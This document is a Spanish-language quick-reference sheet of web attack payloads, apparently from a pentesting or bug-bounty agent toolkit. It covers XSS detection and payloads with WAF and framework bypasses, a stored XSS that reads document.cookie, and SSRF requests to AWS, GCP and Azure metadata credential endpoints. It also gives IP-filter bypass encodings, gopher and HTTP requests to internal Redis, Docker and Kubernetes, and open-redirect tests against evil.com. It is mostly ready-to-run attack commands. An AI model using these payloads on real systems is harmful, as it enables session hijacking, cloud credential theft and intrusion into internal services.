# XSS + SSRF — Payloads de Referencia Rápida

## XSS (Cross-Site Scripting)

### Detección rápida
```bash
# Reflected XSS: buscar dónde se refleja el input
curl -s "TARGET/search?q=CANARY12345" | grep -i "CANARY12345"
# Si aparece sin encodear → candidato a XSS

# Test con caracteres especiales
curl -s "TARGET/search?q=<>\"'&" | grep -oP '[<>"'"'"']'
# Si <> se reflejan sin encodear → XSS probable
```

### Payloads básicos
```
<script>alert(1)</script>
<img src=x onerror=alert(1)>
<svg onload=alert(1)>
<body onload=alert(1)>
"><script>alert(1)</script>
'><script>alert(1)</script>
" onfocus=alert(1) autofocus="
' onfocus=alert(1) autofocus='
javascript:alert(1)
```

### Framework-specific bypass
```
# React/Angular/Vue (auto-escape) — necesitás encontrar dangerouslySetInnerHTML o bypass
# Angular: {{constructor.constructor('alert(1)')()}}
# Vue: {{_c.constructor('alert(1)')()}}

# Si el framework escapa → el kill-test del skeptic dice NO ES XSS
```

### WAF bypass
```
<svg/onload=alert(1)>
<img src=x onerror=prompt(1)>
<details open ontoggle=alert(1)>
<marquee onstart=alert(1)>
<input onfocus=alert(1) autofocus>
<iframe srcdoc="<script>alert(1)</script>">
```

### Stored XSS (más grave)
```bash
# Inyectar en un campo que se persiste y se muestra a otros
curl -s TARGET/api/comments -X POST -H "Cookie: session=ABC" \
  -H "Content-Type: application/json" \
  -d '{"comment":"<img src=x onerror=alert(document.cookie)>"}'

# Verificar que se renderiza
curl -s TARGET/comments | grep "onerror"
```

### DOM XSS
```bash
# Buscar sinks en el JavaScript
sh("curl -s TARGET/app.js | grep -n 'innerHTML\|outerHTML\|document.write\|eval(\|\.html(\|\.append(\|location.hash\|location.search\|document.URL'", focus="innerHTML|write|eval")
```

### Con dalfox (herramienta automática)
```bash
# Scan rápido
dalfox url "TARGET/search?q=test" --silence --only-poc
# Con cookie
dalfox url "TARGET/page?param=test" -C "session=ABC" --silence --only-poc
# Pipe con parámetros descubiertos
echo "TARGET" | katana -d 3 -f qurl | dalfox pipe --silence
```

---

## SSRF (Server-Side Request Forgery)

### Detección
```bash
# 1. Buscar parámetros que acepten URLs
# url=, redirect=, next=, dest=, path=, src=, href=, link=, fetch=, proxy=, callback=, webhook=

# 2. Probar con callback externo (usar webhook.site o similar)
curl -s "TARGET/api/fetch?url=https://WEBHOOK_URL/ssrf-test"
# Si el webhook recibe el request DESDE el IP del servidor → SSRF

# 3. Probar con metadata de nube
curl -s "TARGET/api/fetch?url=http://169.254.169.254/latest/meta-data/"
```

### Payloads por cloud provider
```bash
# AWS (IMDSv1)
http://169.254.169.254/latest/meta-data/
http://169.254.169.254/latest/meta-data/iam/security-credentials/
http://169.254.169.254/latest/user-data/

# GCP
http://metadata.google.internal/computeMetadata/v1/ (necesita header Metadata-Flavor: Google)

# Azure
http://169.254.169.254/metadata/instance?api-version=2021-02-01 (header Metadata: true)

# DigitalOcean
http://169.254.169.254/metadata/v1/
```

### IP bypass (cuando filtran 169.254.x.x)
```
http://0x7f000001/           # 127.0.0.1 en hex
http://2130706433/           # 127.0.0.1 en decimal
http://0177.0.0.1/           # 127.0.0.1 en octal
http://127.1/                # short form
http://[::1]/                # IPv6 localhost
http://[::ffff:127.0.0.1]/   # IPv4-mapped IPv6
http://127.0.0.1.nip.io/     # DNS rebinding
http://0/                    # some systems = 0.0.0.0
http://localhost/
```

### SSRF a servicios internos
```bash
# Redis
curl -s "TARGET/fetch?url=gopher://127.0.0.1:6379/_INFO"
# Elasticsearch
curl -s "TARGET/fetch?url=http://127.0.0.1:9200/_cat/indices"
# Docker API
curl -s "TARGET/fetch?url=http://127.0.0.1:2375/containers/json"
# Kubernetes
curl -s "TARGET/fetch?url=https://kubernetes.default.svc/api/"
```

### Kill-test SSRF (lo que NO es SSRF)
```bash
# Verificar de dónde viene el callback
# Si el request al webhook viene de un CDN (Cloudflare, Akamai) → NO es SSRF
# El callback DEBE venir del IP real del servidor/aplicación
# Compará: IP del callback vs IP que resuelve TARGET
dig +short TARGET_DOMAIN
# Si difieren y el callback viene de un CDN → cliente-side redirect, NO server-side
```

---

## Open Redirect
```bash
# Payloads comunes
curl -s -D- "TARGET/redirect?url=https://evil.com" | grep -i "location:"
curl -s -D- "TARGET/login?next=//evil.com" | grep -i "location:"
curl -s -D- "TARGET/goto?url=/\evil.com" | grep -i "location:"
curl -s -D- "TARGET/redir?to=https:evil.com" | grep -i "location:"

# Si Location: apunta a evil.com → Open Redirect confirmado
```
